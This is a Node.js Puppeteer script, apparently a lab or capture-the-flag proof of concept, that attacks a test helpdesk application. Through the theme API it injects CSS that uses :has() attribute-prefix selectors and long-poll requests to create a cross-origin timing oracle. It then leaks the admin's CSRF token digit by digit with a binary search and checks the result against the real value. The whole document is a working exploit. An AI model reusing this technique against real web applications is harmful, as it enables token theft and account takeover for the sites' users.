const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const HEX = '0123456789abcdef';

const HOLD = `red;background-image:${Array.from({ length: 5 }, (_, i) => `url(/api/live/poll?timeout=6000&a=${i})`).join(',')};`;
function probeCSS(prefix, set) {
  const alts = set.map(c => `:has(input[value^="${prefix}${c}"])`).join(',');
  return `red;background-image:none;&:is(${alts}){background-image:url(/api/live/poll?timeout=3000&m=1);`;
}
function setTheme(primary, surface) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify({ primary, surface });
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(body);
  });
}
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const real = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  const attacker = await browser.newPage(); await attacker.goto(FILES + '/');

  async function holds(set, prefix) {
    await setTheme(HOLD, probeCSS(prefix, set));
    return attacker.evaluate(async helpdesk => {
      const w = window.open(helpdesk + '/settings', 'p');
      await new Promise(r => setTimeout(r, 240));
      let settled = false;
      const t0 = performance.now();
      fetch(`${helpdesk}/api/live/poll?timeout=0&t=${Date.now()}`, { mode: 'no-cors', credentials: 'include' })
        .catch(() => {}).then(() => { settled = true; });
      await new Promise(r => setTimeout(r, 130));
      const stalled = !settled;
      const dt = Math.round(performance.now() - t0);
      if (w) w.close();
      return { stalled, dt };
    }, HELPDESK);
  }
  const started = Date.now();
  let prefix = '';
  let ok = 0;
  for (let i = 0; i < 32; i++) {
    let set = HEX.split('');
    while (set.length > 1) {
      const half = set.slice(0, Math.ceil(set.length / 2));
      const r = await holds(half, prefix);
      set = r.stalled ? half : set.slice(half.length);
    }
    const d = set[0];
    if (d === real[i]) ok++;
    prefix += d;
    if (i % 4 === 3) console.log(`i=${i} prefix=${prefix} ok=${ok} t=${((Date.now() - started) / 1000).toFixed(1)}s`);
  }
  console.log('RESULT', prefix, 'REAL', real, 'MATCH', prefix === real, 'TIME', ((Date.now() - started) / 1000).toFixed(1) + 's');
  await browser.close();
})();
